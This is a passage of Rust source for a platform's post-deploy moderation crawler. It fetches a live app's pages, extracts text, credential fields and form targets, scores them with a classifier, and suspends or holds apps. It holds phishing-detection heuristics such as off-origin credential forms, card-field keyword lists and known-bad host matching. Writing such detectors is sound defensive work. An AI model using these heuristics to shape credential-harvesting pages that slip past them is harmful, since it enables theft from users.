//! The after-live crawl engine (spec §15.2).
//!
//! The pre-live gate reads what a deploy carries; this module reads what the
//! live app renders: pages from D1 rows, fetched APIs, visitor-written text.
//! After every successful deploy, on every abuse report, and periodically for
//! live public/unlisted apps, the engine fetches `/` plus up to
//! [`CrawlConfig::max_pages`] same-origin links through the internal
//! (loopback) path, extracts the visible text, password/card fields and form
//! targets, classifies the text with the same Jev client and gate thresholds,
//! and acts:
//!
//! | Signal | Result |
//! | --- | --- |
//! | Hard phishing: credentials posted off-origin, a brand name with a
//! password/card field, a link to a known-bad host | **suspend** |
//! | Jev `minors > 0.5`, `phishing > 0.9` or `round(severity) == 3` |
//! **suspend** (451, fleet stopped, email, admin queue) |
//! | Jev `profanity >= 0.5` on a rendered page | **hold** (503, email, queue) |
//! | Jev `round(severity) == 2`, or `hate >= 0.5` | queue only |
//! | Jev unavailable | **fail open**: no state change, logged and retried |
//! | Gate holds every classifier slot | **defer**: no row, no watermark; the next sweep retries |
//!
//! Fail-open is the deliberate difference from the pre-live gate (which fails
//! closed): a live app keeps serving through a Jev outage, and the next sweep
//! retries it. See the §15 dated note.
//!
//! The engine never touches the network beyond loopback: a native app's own
//! fleet, or the configured Noite edge for a hosted app and only while its
//! shared external-ingress proof is fresh. It never wakes a sleeping fleet:
//! the sweep only crawls awake apps (spec: public apps are re-crawled daily
//! *while awake*). Unchanged pages skip Jev: when the crawl's page hashes
//! match the previous crawl, the
use std::collections::HashMap;
use std::future::Future;
use std::sync::Arc;
use std::time::Duration;

use http_body_util::BodyExt as _;
use sha2::{Digest, Sha256};
use sqlx::{SqliteConnection, SqlitePool};

use crate::apps::{brand_in_text, App, ModerationState};
use crate::config::CrawlConfig;
use crate::moderation::jev::{ChunkScores, CrawlClassify, JevClient};
use crate::platform::edge_client::EdgeHttpClient;
use crate::platform::ingress::EdgeIngress;

/// How often the periodic sweep looks for due apps.
pub const SWEEP_INTERVAL: Duration = Duration::from_secs(300);
/// Cap on one crawl's due list per sweep tick.
const SWEEP_BATCH: i64 = 25;
/// Cap on one fetched page body: rendered pages are small; anything bigger
/// is truncated before extraction.
const MAX_PAGE_BYTES: usize = 1024 * 1024;
/// Cap on the text sent to Jev per crawl.
const MAX_CRAWL_TEXT_BYTES: usize = 256 * 1024;
/// Cap on link targets collected per page (the crawl budget caps the fetch).
const MAX_LINKS_PER_PAGE: usize = 64;
/// `request_review` refuses a held app crawled inside this window: the crawl
/// that held it just ran, and a retry seconds later adds nothing.
pub const REVIEW_COOLDOWN_MS: i64 = 120_000;

/// Whether one hosted response is actual app content rather than a Noite
/// state page or an outer refusal. The edge answers a non-active project
/// before any fleet (`503` held, `451` suspended, `410` expired) and the
/// external authority denies before forwarding (`403`); neither says
/// anything about the app's text, so a crawl must not read it as clean.
/// A `200` with no renderable body is a non-app answer too.
fn hosted_page_is_evidence(page: &FetchedPage) -> bool {
    if page.status != 200 || page.body.is_empty() {
        return false;
    }
    page.content_type.is_empty()
        || page.content_type.contains("text/html")
        || page.content_type.contains("text/plain")
}

/// One fetched page.
#[derive(Debug, Clone)]
pub struct FetchedPage {
    pub path: String,
    pub status: u16,
    pub content_type: String,
    pub body: Vec<u8>,
}

pub trait PageFetch: Send + Sync {
    fn fetch(&self, path: &str) -> impl Future<Output = Result<FetchedPage, String>> + Send;

    /// The hosted release this fetcher is reading, when it can identify
    /// one. `Ok(None)` means the fetcher does not bind a hosted release
    /// (native loopback and test fetchers); a hosted fetcher answers
    /// `Ok(Some(sha))` or refuses when it cannot prove the serving release.
    fn release_binding(&self) -> impl Future<Output = Result<Option<String>, String>> + Send {
        async { Ok(None) }
    }

    /// Whether `release` is still the release serving the hosted app. Only
    /// called for a `Some` binding; a failed read counts as moved so a
    /// verdict is never applied to a release that cannot be confirmed.
    fn release_current(&self, _release: &str) -> impl Future<Output = Result<bool, String>> + Send {
        async { Ok(true) }
    }
}

/// The production fetcher: plain HTTP to the fleet's loopback port with the
/// spec's per-page timeout. The fleet is already awake (the crawl only runs
/// for awake apps), so this never wakes anything.
pub struct LoopbackFetch {
    client: reqwest::Client,
    base: String,
    max_bytes: usize,
}

impl LoopbackFetch {
    pub fn new(port: u16, timeout: Duration) -> anyhow::Result<Self> {
        let client = reqwest::Client::builder()
            .timeout(timeout)
            .redirect(reqwest::redirect::Policy::none())
            .build()
            .map_err(|e| anyhow::anyhow!("building the crawl client: {e:#}"))?;
        Ok(Self {
            client,
            base: format!("http://127.0.0.1:{port}"),
            max_bytes: MAX_PAGE_BYTES,
        })
    }
}

/// Read one response into a [`FetchedPage`], keeping at most `max_bytes` of
/// the body. The read is incremental and stops at the cap: an oversized,
/// unbounded or understated-`Content-Length` response never buffers past the
/// budget, and the rest of the connection is dropped instead of drained. Any
/// body bytes reqwest produces count, decoded streaming included. While the
/// body is still inside the budget, a transport failure or an end before the
/// declared length is an error, never a short body a caller could read as
/// content; once the cap is reached the unread tail is not validated.
async fn read_page(
    path: &str,
    mut res: reqwest::Response,
    max_bytes: usize,
) -> Result<FetchedPage, String> {
    let status = res.status().as_u16();
    let content_type = res
        .headers()
        .get(reqwest::header::CONTENT_TYPE)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .to_string();
    let mut body = Vec::new();
    while body.len() < max_bytes {
        let Some(chunk) = res.chunk().await.map_err(|e| e.to_string())? else {
            break;
        };
        let room = max_bytes - body.len();
        if chunk.len() >= room {
            body.extend_from_slice(&chunk[..room]);
            break;
        }
        body.extend_from_slice(&chunk);
    }
    Ok(FetchedPage {
        path: path.to_string(),
        status,
        content_type,
        body,
    })
}

impl PageFetch for LoopbackFetch {
    async fn fetch(&self, path: &str) -> Result<FetchedPage, String> {
        let url = format!("{}{path}", self.base);
        let res = self
            .client
            .get(&url)
            .send()
            .await
            .map_err(|e| e.to_string())?;
        read_page(path, res, self.max_bytes).await
    }
}

/// Fetch a hosted app's pages through Noite's loopback edge with the app's
/// public Host, exactly like the phase-3 proxy hop. Only same-origin paths
/// derived from the fetched pages reach it; the base and host are operator
/// config (the configured edge origin and the app's slug), never crawled
/// content, so a page cannot redirect the crawl to an arbitrary destination.
///
/// Every fetch re-checks the shared [`EdgeIngress`] proof the proxy forwards
/// with: a proof that expired or was revoked mid-crawl refuses the next page
/// instead of trusting the attestation that held when the crawl started.
pub struct EdgeFetch {
    client: EdgeHttpClient,
    base: String,
    host: String,
    max_bytes: usize,
    ingress: Arc<EdgeIngress>,
    timeout: Duration,
    /// Hosted release reader, absent in fetch-only tests.
    noite: Option<crate::platform::NoitePlatform>,
    project: Option<crate::platform::ProjectRef>,
}

impl EdgeFetch {
    pub fn with_client(
        client: EdgeHttpClient,
        host: &str,
        ingress: Arc<EdgeIngress>,
        timeout: Duration,
    ) -> Self {
        Self {
            base: client.base(),
            client,
            host: host.to_string(),
            max_bytes: MAX_PAGE_BYTES,
            ingress,
            timeout,
            noite: None,
            project: None,
        }
    }

    pub(crate) fn with_release(
        mut self,
        noite: crate::platform::NoitePlatform,
        project: crate::platform::ProjectRef,
    ) -> Self {
        self.noite = Some(noite);
        self.project = Some(project);
        self
    }

    async fn serving_release(&self) -> Result<Option<String>, String> {
        let Some(noite) = &self.noite else {
            return Ok(None);
        };
        let project = self
            .project
            .as_ref()
            .ok_or_else(|| "hosted crawl has no project reference".to_string())?;
        noite
            .serving_sha(project)
            .await
            .map_err(|err| format!("hosted release lookup failed: {err}"))
    }
}

impl PageFetch for EdgeFetch {
    async fn release_binding(&self) -> Result<Option<String>, String> {
        if self.noite.is_none() {
            return Ok(None);
        }
        let Some(release) = self.serving_release().await? else {
            return Err("hosted app has no serving release".to_string());
        };
        Ok(Some(release))
    }

    async fn release_current(&self, release: &str) -> Result<bool, String> {
        if self.noite.is_none() {
            return Ok(true);
        }
        Ok(self.serving_release().await?.as_deref() == Some(release))
    }

    async fn fetch(&self, path: &str) -> Result<FetchedPage, String> {
        if let Err(reason) = self.ingress.is_ready() {
            return Err(format!("hosted ingress not ready: {reason}"));
        }
        // Only paths the crawl derived from a same-origin link are valid;
        // an absolute or scheme-relative target is never forwarded.
        if !path.starts_with('/')
            || path.starts_with("//")
            || path.bytes().any(|b| b == b'\r' || b == b'\n')
        {
            return Err(format!("hosted crawl path {path:?} is not same-origin"));
        }
        let url = format!("{}{path}", self.base);
        // External-ingress Noite trusts the co-located product's forwarded
        // headers; the loopback source address is the only admitted peer.
        let request = hyper::Request::builder()
            .method(hyper::Method::GET)
            .uri(url)
            .header(hyper::header::HOST, &self.host)
            .header(hyper::header::ACCEPT, "*/*")
            .header("x-forwarded-host", &self.host)
            .header("x-forwarded-for", "127.0.0.1")
            .header("cf-connecting-ip", "127.0.0.1")
            .header("x-forwarded-proto", "https")
            .body(axum::body::Body::empty())
            .map_err(|err| err.to_string())?;
        tokio::time::timeout(self.timeout, async {
            let res = self
                .client
                .request(request)
                .await
                .map_err(|err| err.to_string())?;
            read_edge_page(path, res, self.max_bytes).await
        })
        .await
        .map_err(|_| "hosted edge request timed out".to_string())?
    }
}

async fn read_edge_page(
    path: &str,
    mut res: hyper::Response<hyper::body::Incoming>,
    max_bytes: usize,
) -> Result<FetchedPage, String> {
    let status = res.status().as_u16();
    let content_type = res
        .headers()
        .get(hyper::header::CONTENT_TYPE)
        .and_then(|value| value.to_str().ok())
        .unwrap_or("")
        .to_string();
    let mut body = Vec::new();
    while body.len() < max_bytes {
        let Some(frame) = res.body_mut().frame().await else {
            break;
        };
        let frame = frame.map_err(|err| err.to_string())?;
        let Ok(data) = frame.into_data() else {
            continue;
        };
        let room = max_bytes - body.len();
        if data.len() >= room {
            body.extend_from_slice(&data[..room]);
            break;
        }
        body.extend_from_slice(&data);
    }
    Ok(FetchedPage {
        path: path.to_string(),
        status,
        content_type,
        body,
    })
}

/// Which platform's fetcher one crawl uses. The sweep and the report path
/// select it per app so a hosted app never falls back to a native loopback
/// port (which would scan nothing and silently skip moderation).
pub enum CrawlFetch {
    Native(LoopbackFetch),
    Hosted(Box<EdgeFetch>),
}

impl PageFetch for CrawlFetch {
    async fn fetch(&self, path: &str) -> Result<FetchedPage, String> {
        match self {
            CrawlFetch::Native(fetch) => fetch.fetch(path).await,
            CrawlFetch::Hosted(fetch) => fetch.fetch(path).await,
        }
    }

    async fn release_binding(&self) -> Result<Option<String>, String> {
        match self {
            CrawlFetch::Native(_) => Ok(None),
            CrawlFetch::Hosted(fetch) => fetch.release_binding().await,
        }
    }

    async fn release_current(&self, release: &str) -> Result<bool, String> {
        match self {
            CrawlFetch::Native(_) => Ok(true),
            CrawlFetch::Hosted(fetch) => fetch.release_current(release).await,
        }
    }
}

/// Everything the hosted crawl needs to reach one app's pages: the
/// configured loopback Noite edge, the domain the app host sits under, and
/// the same live external-ingress proof handle the proxy forwards with.
/// `OUTER_CRAWL_HOSTED` (default off) is the switch; without it hosted apps
/// stay out of every crawl path exactly as before.
#[derive(Clone)]
pub struct HostedCrawl {
    /// Shared, already-built edge transport. `None` refuses the crawl rather
    /// than building a second transport with different semantics.
    pub edge_client: Option<EdgeHttpClient>,
    pub apps_domain: String,
    /// `ProxyState::edge_ready` by identity. A missing handle is a wiring
    /// gap, and an unproven or stale one refuses the crawl: hosted pages are
    /// never fetched on config alone, and never fall back to a native port.
    pub edge_ready: Option<Arc<EdgeIngress>>,
    /// Hosted release reader: a crawl binds its verdict to the production
    /// SHA serving when its pages were fetched, so a verdict from an older
    /// release is discarded after a newer one goes live.
    pub noite: Option<crate::platform::NoitePlatform>,
}

impl HostedCrawl {
    /// The public host one hosted app serves at.
    pub fn host(&self, app: &App) -> String {
        format!("{}.{}", app.slug, self.apps_domain)
    }

    fn fetch(&self, app: &App, timeout: Duration) -> Result<(CrawlFetch, String), String> {
        let ingress = self.edge_ready.as_ref().ok_or_else(|| {
            "no shared Noite external-ingress proof handle (hosted forwarding is configured)"
                .to_string()
        })?;
        // The one freshness policy: `EdgeIngress::is_ready` (probed by the
        // proxy's background task), never a second age check here.
        ingress
            .is_ready()
            .map_err(|reason| format!("hosted ingress not ready: {reason}"))?;
        let host = self.host(app);
        let client = self
            .edge_client
            .clone()
            .ok_or_else(|| "hosted edge transport is not configured".to_string())?;
        let mut fetch = EdgeFetch::with_client(client, &host, ingress.clone(), timeout);
        if let Some(noite) = &self.noite {
            let project = crate::platform::project_ref(app)
                .map_err(|err| format!("hosted crawl project: {err}"))?;
            fetch = fetch.with_release(noite.clone(), project);
        }
        Ok((
            CrawlFetch::Hosted(Box::new(fetch)),
            format!("https://{host}/"),
        ))
    }
}

/// The fetcher and page root for one app, or `None` when this process cannot
/// crawl it (native port unavailable, or a hosted app with hosted crawling
/// unconfigured, unproven or stale). The report path and the sweep share this
/// one selection; a hosted app never falls back to a native loopback port.
pub fn fetch_for(
    app: &App,
    hosted: Option<&HostedCrawl>,
    timeout: Duration,
) -> Option<(CrawlFetch, String)> {
    match app.platform {
        crate::platform::PlatformKind::Native => {
            let port = app.port?;
            LoopbackFetch::new(port, timeout).ok().map(|fetch| {
                (
                    CrawlFetch::Native(fetch),
                    format!("https://{}.outer.now/", app.slug),
                )
            })
        }
        crate::platform::PlatformKind::Noite => match hosted {
            Some(hosted) => match hosted.fetch(app, timeout) {
                Ok(pair) => Some(pair),
                Err(reason) => {
                    tracing::warn!(
                        slug = %app.slug,
                        reason = %reason,
                        "after-live crawl: refusing a hosted app without a fresh ingress proof"
                    );
                    None
                }
            },
            // Hosted crawling is off (or the edge is unconfigured): never
            // scan the app's native loopback port, which serves nothing.
            None => None,
        },
    }
}

/// What extraction found on one rendered page.
#[derive(Debug, Clone, Default)]
pub struct PageReport {
    pub path: String,
    /// Visible text lines, in document order.
    pub texts: Vec<String>,
    /// A password or card field rendered anywhere on the page.
    pub has_credential_field: bool,
    /// Form targets posting to another origin.
    pub off_origin_targets: Vec<String>,
    /// A credential field inside a form posting to another origin.
    pub credential_posted_off_origin: Option<String>,
    /// A brand name rendered next to the credential field's page.
    pub brand: Option<String>,
    /// A link or form target on a known-bad host.
    pub bad_host_hit: Option<String>,
    /// Same-origin follow-ups (path + query), in document order, deduped.
    pub links: Vec<String>,
}

/// The crawl's verdict over the app.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CrawlVerdict {
    Pass,
    Queue,
    Hold,
    Suspend,
    /// Jev was unreachable (fail open), `/` could not be fetched, or the
    /// hosted release moved before the verdict applied: no state change,
    /// logged, retried by the next sweep.
    Error,
}

impl CrawlVerdict {
    pub fn as_str(self) -> &'static str {
        match self {
            CrawlVerdict::Pass => "pass",
            CrawlVerdict::Queue => "queue",
            CrawlVerdict::Hold => "hold",
            CrawlVerdict::Suspend => "suspend",
            CrawlVerdict::Error => "error",
        }
    }
}

/// One crawl finding, shaped like the gate's `{path, category, signal,
/// score}` rows plus a human-readable excerpt.
#[derive(Debug, Clone, serde::Serialize)]
pub struct CrawlFinding {
    pub page: String,
    pub category: String,
    pub signal: String,
    pub score: f64,
    pub excerpt: String,
}

/// What one crawl decided.
#[derive(Debug, Clone)]
pub struct CrawlResult {
    pub verdict: CrawlVerdict,
    pub findings: Vec<CrawlFinding>,
    /// Pages actually fetched (including `/`).
    pub pages_crawled: usize,
    /// The crawl matched the previous crawl's pages: Jev was skipped and no
    /// new check row was written, only the watermark advanced.
    pub skipped_unchanged: bool,
}

/// Which safety notice a crawl mail carries: the debounce ledger keys one
/// mail per app per kind per day, so a flapping hold cannot page the owner
/// on every flap.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CrawlMailKind {
    Hold,
    Suspend,
    Lift,
}

impl CrawlMailKind {
    fn ledger_kind(&self) -> &'static str {
        match self {
            CrawlMailKind::Hold => "moderation_hold",
            CrawlMailKind::Suspend => "moderation_suspend",
            CrawlMailKind::Lift => "moderation_lift",
        }
    }
}

/// Side effects the caller performs after [`crawl_app`] records the verdict:
/// the crawl owns the database rows, the caller owns the fleet, the edge and
/// the mailbox.
#[derive(Debug, Clone, Default)]
pub struct CrawlEffects {
    pub email_to: Option<String>,
    pub email_subject: Option<String>,
    pub email_body: Option<String>,
    pub email_kind: Option<CrawlMailKind>,
    pub stop_fleet: bool,
    pub purge_host: bool,
}

/// Extract one page's signals. Pure: `page_url` is the page's public URL
/// (only its host and path matter), `bad_hosts` the operator's known-bad
/// list. Tags are scanned by hand — no HTML parser on the hot path — with
/// `script`/`style`/`noscript`/`template` contents and comments skipped.
pub fn extract_page(html: &str, page_url: &url::Url, bad_hosts: &[String]) -> PageReport {
    let mut out = PageReport::default();
    let page_host = page_url.host_str().unwrap_or("").to_ascii_lowercase();
    let mut texts: Vec<String> = Vec::new();
    let mut current_text = String::new();
    let mut skip_tag: Option<String> = None;
    let mut in_form_target: Option<url::Url> = None;
    let mut form_has_credential = false;

    let bytes = html.as_bytes();
    let mut i = 0;
    // Flush the running text node, split into non-empty lines.
    let flush = |current: &mut String, texts: &mut Vec<String>| {
        let collapsed = current.split_whitespace().collect::<Vec<_>>().join(" ");
        if !collapsed.is_empty() {
            for line in collapsed.split('\n') {
                let line = line.trim();
                if !line.is_empty() {
                    texts.push(line.to_string());
                }
            }
        }
        current.clear();
    };

    while i < bytes.len() {
        // Raw text: inside script/style/noscript/template only the matching
        // close tag ends the content, and everything up to it is data. A bare
        // `<` in inline JS (`i<0?[p,""]`) is not a tag: treating it as one
        // ran to the real close tag's `>` and left the skip state set, so
        // every tag and text node after the script was ignored.
        if let Some(name) = skip_tag.as_deref() {
            if bytes[i] == b'<' {
                match raw_text_close_end(html, i, name) {
                    RawTextClose::Closed(next) => {
                        skip_tag = None;
                        current_text.push(' ');
                        i = next;
                        continue;
                    }
                    RawTextClose::Unclosed => {
                        // This candidate has no `>` before EOF, so the
                        // document ends inside the raw text and nothing can
                        // close it. Stop once instead of rescanning to EOF
                        // for every later `</name` prefix.
                        i = bytes.len();
                        continue;
                    }
                    RawTextClose::No => {}
                }
            }
            i += 1;
            continue;
        }
        if bytes[i] == b'<' {
            // Comment: skip to `-->`.
            if html[i..].starts_with("<!--") {
                if let Some(end) = html[i..].find("-->") {
                    i += end + 3;
                } else {
                    break;
                }
                continue;
            }
            // Find the tag end, respecting quotes.
            let mut j = i + 1;
            let mut quote = None;
            while j < bytes.len() {
                let c = bytes[j];
                if let Some(q) = quote {
                    if c == q {
                        quote = None;
                    }
                } else if c == b'"' || c == b'\'' {
                    quote = Some(c);
                } else if c == b'>' {
                    break;
                }
                j += 1;
            }
            if j >= bytes.len() {
                break;
            }
            // Block boundaries end the running text node; inline tags (`<b>`,
            // `<span>`, `<a>`) only separate with a space, so `Hello
            // <b>world</b>` stays one line.
            let tag = &html[i + 1..j];
            let closing = tag.starts_with('/');
            let name = tag
                .trim_start_matches('/')
                .split(|c: char| c.is_whitespace() || c == '/')
                .next()
                .unwrap_or("")
                .to_ascii_lowercase();
            if is_block(&name) {
                flush(&mut current_text, &mut texts);
            } else {
                current_text.push(' ');
            }
            if closing {
                if name == "form" {
                    in_form_target = None;
                    form_has_credential = false;
                }
            } else if matches!(name.as_str(), "script" | "style" | "noscript" | "template") {
                skip_tag = Some(name.clone());
            } else if name == "meta" {
                // Search-snippet copy is page copy: the description-ish
                // `content` reads on every results page.
                let attrs = parse_attrs(tag);
                let kind = attrs
                    .get("name")
                    .or_else(|| attrs.get("property"))
                    .map(|s| s.to_ascii_lowercase())
                    .unwrap_or_default();
                if matches!(
                    kind.as_str(),
                    "description"
                        | "og:title"
                        | "og:description"
                        | "twitter:title"
                        | "twitter:description"
                ) {
                    push_attr_text(&mut texts, attrs.get("content"));
                }
            } else if name == "input" {
                let attrs = parse_attrs(tag);
                let kind = attrs.get("type").map(|s| s.to_ascii_lowercase());
                let name_attr = attrs.get("name").cloned().unwrap_or_default();
                let id_attr = attrs.get("id").cloned().unwrap_or_default();
                let auto = attrs.get("autocomplete").cloned().unwrap_or_default();
                let is_password = kind.as_deref() == Some("password");
                let is_card = is_card_field(kind.as_deref(), &name_attr, &id_attr, &auto);
                if is_password || is_card {
                    out.has_credential_field = true;
                    if let Some(target) = in_form_target.clone() {
                        if is_off_origin(&target, &page_host) {
                            out.credential_posted_off_origin = Some(target.to_string());
                        }
                        form_has_credential = true;
                    }
                }
                let _ = form_has_credential;
                push_attr_text(&mut texts, attrs.get("alt"));
                push_attr_text(&mut texts, attrs.get("title"));
                push_attr_text(&mut texts, attrs.get("placeholder"));
                push_attr_text(&mut texts, attrs.get("aria-label"));
                push_attr_text(&mut texts, attrs.get("aria-description"));
                if kind.as_deref() != Some("hidden") {
                    push_attr_text(&mut texts, attrs.get("value"));
                }
            } else if name == "form" {
                let attrs = parse_attrs(tag);
                let target = attrs
                    .get("action")
                    .and_then(|a| page_url.join(a).ok())
                    .unwrap_or_else(|| page_url.clone());
                if is_off_origin(&target, &page_host) {
                    push_unique(&mut out.off_origin_targets, target.to_string());
                }
                if let Some(hit) = host_hit(&target, bad_hosts) {
                    out.bad_host_hit = Some(hit);
                }
                in_form_target = Some(target);
            } else if name == "a" {
                let attrs = parse_attrs(tag);
                if let Some(href) = attrs.get("href") {
                    if let Ok(target) = page_url.join(href) {
                        if matches!(target.scheme(), "http" | "https")
                            && target
                                .host_str()
                                .unwrap_or("")
                                .eq_ignore_ascii_case(&page_host)
                            && !target.path().starts_with("/.outer/")
                            && out.links.len() < MAX_LINKS_PER_PAGE
                        {
                            let mut path = target.path().to_string();
                            if let Some(q) = target.query() {
                                path.push('?');
                                path.push_str(q);
                            }
                            if !(path == "#" || path.is_empty()) && !out.links.contains(&path) {
                                out.links.push(path);
                            }
                        }
                        if let Some(hit) = host_hit(&target, bad_hosts) {
                            out.bad_host_hit = Some(hit);
                        }
                    }
                }
                push_attr_text(&mut texts, attrs.get("title"));
                push_attr_text(&mut texts, attrs.get("aria-label"));
            } else if name == "button" || name == "option" {
                // The control's label when it has no text child.
                let attrs = parse_attrs(tag);
                push_attr_text(&mut texts, attrs.get("alt"));
                push_attr_text(&mut texts, attrs.get("title"));
                push_attr_text(&mut texts, attrs.get("aria-label"));
                push_attr_text(&mut texts, attrs.get("aria-description"));
                push_attr_text(&mut texts, attrs.get("value"));
            } else {
                // Any other tag: tooltips, placeholders and accessible
                // names read to visitors, so they read to Jev.
                let attrs = parse_attrs(tag);
                push_attr_text(&mut texts, attrs.get("alt"));
                push_attr_text(&mut texts, attrs.get("title"));
                push_attr_text(&mut texts, attrs.get("placeholder"));
                push_attr_text(&mut texts, attrs.get("aria-label"));
                push_attr_text(&mut texts, attrs.get("aria-description"));
            }
            i = j + 1;
        } else {
            // Text node: run to the next `<`, decoding entities on flush.
            let start = i;
            while i < bytes.len() && bytes[i] != b'<' {
                i += 1;
            }
            current_text.push_str(&decode_entities(&html[start..i]));
            current_text.push(' ');
        }
    }
    flush(&mut current_text, &mut texts);
    out.texts = texts;
    if out.has_credential_field {
        let joined = out.texts.join("\n");
        if let Some(brand) = brand_in_text(&joined) {
            out.brand = Some(brand.to_string());
        }
    }
    out
}

/// What one `</name` candidate at a `<` in raw text turned out to be.
enum RawTextClose {
    /// Not `</name` with an HTML boundary: ordinary data.
    No,
    /// A close tag ended; the index is just past its final `>`.
    Closed(usize),
    /// `</name` matched but its tag has no `>` before EOF, so the raw text
    /// can never close.
    Unclosed,
}

/// The HTML tag tokenizer's states, from the character after the end-tag
/// name. Mirrors the spec so a crafted end tag closes exactly where a browser
/// ends it.
#[derive(Clone, Copy)]
enum TagState {
    BeforeAttributeName,
    AttributeName,
    AfterAttributeName,
    BeforeValue,
    DoubleQuotedValue,
    SingleQuotedValue,
    AfterQuotedValue,
    UnquotedValue,
    SelfClosingStart,
}

/// Scan a raw-text close tag (script, style, noscript, template) at `start`.
/// HTML ends raw text only at a case-insensitive `</name` followed by
/// whitespace, `/` or `>`, and the end tag itself is tokenized by the full
/// attribute state machine: quotes and `<` inside an attribute name are
/// literal, a leading `=` starts an attribute name, and a `>` inside a quoted
/// value is data. The tag ends at the first `>` in any state that emits it.
fn raw_text_close_end(html: &str, start: usize, name: &str) -> RawTextClose {
    let Some(rest) = html.get(start..) else {
        return RawTextClose::No;
    };
    let rest = rest.as_bytes();
    if rest.len() < name.len() + 2 || !rest.starts_with(b"</") {
        return RawTextClose::No;
    }
    let after = &rest[2..];
    if after.len() < name.len() || !after[..name.len()].eq_ignore_ascii_case(name.as_bytes()) {
        return RawTextClose::No;
    }
    let Some(boundary) = after.get(name.len()).copied() else {
        return RawTextClose::No;
    };
    if !matches!(
        boundary,
        b' ' | b'\t' | b'\n' | b'\r' | b'\x0c' | b'/' | b'>'
    ) {
        return RawTextClose::No;
    }
    let mut k = 2 + name.len();
    let mut state = TagState::BeforeAttributeName;
    loop {
        let Some(&c) = rest.get(k) else {
            // EOF in any tag state discards the token: the document ends
            // inside the raw text and nothing can close it.
            return RawTextClose::Unclosed;
        };
        match state {
            TagState::BeforeAttributeName => match c {
                b' ' | b'\t' | b'\n' | b'\r' | b'\x0c' => k += 1,
                b'/' => {
                    state = TagState::SelfClosingStart;
                    k += 1;
                }
                b'>' => return RawTextClose::Closed(start + k + 1),
                // Unexpected-equals-sign-before-attribute-name: the `=` is
                // the first character of a new attribute name, not a value
                // separator (get this wrong and the page is swallowed).
                b'=' => {
                    state = TagState::AttributeName;
                    k += 1;
                }
                _ => state = TagState::AttributeName,
            },
            TagState::AttributeName => match c {
                b' ' | b'\t' | b'\n' | b'\r' | b'\x0c' => {
                    state = TagState::AfterAttributeName;
                    k += 1;
                }
                b'/' => {
                    state = TagState::SelfClosingStart;
                    k += 1;
                }
                b'=' => {
                    state = TagState::BeforeValue;
                    k += 1;
                }
                b'>' => return RawTextClose::Closed(start + k + 1),
                // Quotes and `<` are literal name characters here.
                _ => k += 1,
            },
            TagState::AfterAttributeName => match c {
                b' ' | b'\t' | b'\n' | b'\r' | b'\x0c' => k += 1,
                b'/' => {
                    state = TagState::SelfClosingStart;
                    k += 1;
                }
                b'=' => {
                    state = TagState::BeforeValue;
                    k += 1;
                }
                b'>' => return RawTextClose::Closed(start + k + 1),
                _ => state = TagState::AttributeName,
            },
            TagState::BeforeValue => match c {
                b' ' | b'\t' | b'\n' | b'\r' | b'\x0c' => k += 1,
                b'"' => {
                    state = TagState::DoubleQuotedValue;
                    k += 1;
                }
                b'\'' => {
                    state = TagState::SingleQuotedValue;
                    k += 1;
                }
                b'>' => return RawTextClose::Closed(start + k + 1),
                _ => state = TagState::UnquotedValue,
            },
            TagState::DoubleQuotedValue => {
                if c == b'"' {
                    state = TagState::AfterQuotedValue;
                }
                k += 1;
            }
            TagState::SingleQuotedValue => {
                if c == b'\'' {
                    state = TagState::AfterQuotedValue;
                }
                k += 1;
            }
            TagState::AfterQuotedValue => match c {
                b' ' | b'\t' | b'\n' | b'\r' | b'\x0c' => {
                    state = TagState::BeforeAttributeName;
                    k += 1;
                }
                b'/' => {
                    state = TagState::SelfClosingStart;
                    k += 1;
                }
                b'>' => return RawTextClose::Closed(start + k + 1),
                _ => state = TagState::BeforeAttributeName,
            },
            TagState::UnquotedValue => match c {
                b' ' | b'\t' | b'\n' | b'\r' | b'\x0c' => {
                    state = TagState::BeforeAttributeName;
                    k += 1;
                }
                b'>' => return RawTextClose::Closed(start + k + 1),
                _ => k += 1,
            },
            TagState::SelfClosingStart => match c {
                b'>' => return RawTextClose::Closed(start + k + 1),
                _ => state = TagState::BeforeAttributeName,
            },
        }
    }
}

/// Tags that end the running text node. Everything else is inline and only
/// separates words with a space.
fn is_block(name: &str) -> bool {
    matches!(
        name,
        "p" | "div"
            | "br"
            | "hr"
            | "li"
            | "ul"
            | "ol"
            | "tr"
            | "td"
            | "th"
            | "section"
            | "article"
            | "header"
            | "footer"
            | "main"
            | "nav"
            | "aside"
            | "blockquote"
            | "pre"
            | "title"
            | "h1"
            | "h2"
            | "h3"
            | "h4"
            | "h5"
            | "h6"
    )
}

/// A card-number, CVC or expiry field: the `autocomplete="cc-*"` family, or
/// a name/id that says card.
fn is_card_field(kind: Option<&str>, name: &str, id: &str, autocomplete: &str) -> bool {
    if autocomplete.to_ascii_lowercase().starts_with("cc-") {
        return true;
    }
    if !matches!(kind, None | Some("text") | Some("tel") | Some("number")) {
        return false;
    }
    let hay = format!("{name} {id}").to_lowercase();
    [
        "card", "cc-num", "ccnum", "cvc", "cvv", "expir", "cc-exp", "ccexp",
    ]
    .iter()
    .any(|needle| hay.contains(needle))
}

fn is_off_origin(target: &url::Url, page_host: &str) -> bool {
    target
        .host_str()
        .is_some_and(|h| !h.eq_ignore_ascii_case(page_host))
}

/// The bad-host entry the target sits on (exact or subdomain), if any.
fn host_hit(target: &url::Url, bad_hosts: &[String]) -> Option<String> {
    let host = target.host_str()?.to_ascii_lowercase();
    bad_hosts.iter().find_map(|entry| {
        let entry = entry.to_ascii_lowercase();
        if host == entry || host.ends_with(format!(".{entry}").as_str()) {
            Some(entry)
        } else {
            None
        }
    })
}

fn push_unique(out: &mut Vec<String>, value: String) {
    if !out.contains(&value) {
        out.push(value);
    }
}

/// `name="value"`, `name='value'`, `name=value` and bare `name`, lowercased.
/// The tag name (first token) is skipped.
fn parse_attrs(tag: &str) -> HashMap<String, String> {
    let mut attrs = HashMap::new();
    let mut rest = tag
        .split_once(|c: char| c.is_whitespace())
        .map(|(_, tail)| tail)
        .unwrap_or("")
        .trim_start_matches('/');
    while !rest.is_empty() {
        rest = rest.trim_start();
        if rest.is_empty() || rest.starts_with('/') {
            break;
        }
        let name_end = rest
            .find(|c: char| c.is_whitespace() || c == '=' || c == '/')
            .unwrap_or(rest.len());
        let name = rest[..name_end].to_ascii_lowercase();
        rest = rest[name_end..].trim_start();
        if name.is_empty() {
            break;
        }
        if !rest.starts_with('=') {
            attrs.insert(name, String::new());
            continue;
        }
        rest = rest[1..].trim_start();
        let (value, tail) =
